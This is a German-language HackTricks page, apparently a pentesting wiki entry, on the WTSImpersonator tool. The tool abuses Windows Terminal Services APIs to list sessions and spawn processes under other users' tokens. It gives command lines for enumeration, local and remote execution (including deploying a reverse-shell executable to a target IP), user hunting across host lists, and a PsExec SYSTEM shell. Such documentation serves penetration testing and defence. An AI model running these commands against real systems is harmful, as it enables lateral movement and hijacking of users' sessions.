# <span class="translation-source-anchor" id="wts-impersonator"></span>WTS-Imitator

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator** von Omri Baso verwendet Windows-Terminaldienste-APIs, die über die RPC-Named-Pipe `\\pipe\LSM_API_service` bereitgestellt werden, um angemeldete Sitzungen aufzulisten und einen Prozess mit dem Token eines ausgewählten Benutzers zu starten. Es unterstützt sowohl die lokale Auflistung und Ausführung als auch remote Workflows auf Dienstbasis.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Kernfunktionen

Der lokale Ausführungsablauf verwendet die folgende API-Sequenz:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Module und Verwendung

- **Benutzer auflisten:** Das Tool kann Sitzungen auf dem lokalen oder einem Remotehost auflisten.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Gib remote eine IP-Adresse oder einen Hostnamen an:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Befehle ausführen:** Die Module `exec` und `exec-remote` benötigen einen Dienstkontext. Microsoft dokumentiert, dass `WTSQueryUserToken` erfordert, dass der Aufrufer als `LocalSystem` mit dem Privileg `SE_TCB_NAME` ausgeführt wird.<sup>[[2]](#references)</sup>

  - Lokale Befehlsausführung:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec kann zum Testen eine Eingabeaufforderung als `LocalSystem` starten:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Remote-Befehlsausführung:** Der Remote-Modus erstellt auf dem Ziel einen Dienst in einem PsExec-ähnlichen Ablauf und erfordert daher die Berechtigung, diesen Dienst zu installieren und zu starten.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Benutzersuche:** Das Modul `user-hunter` durchsucht eine Hostliste nach der Sitzung eines bestimmten Benutzers und versucht, das angegebene Programm in diesem Kontext auszuführen.<sup>[[1]](#references)</sup>
  - Anwendungsbeispiel:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: Funktion `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
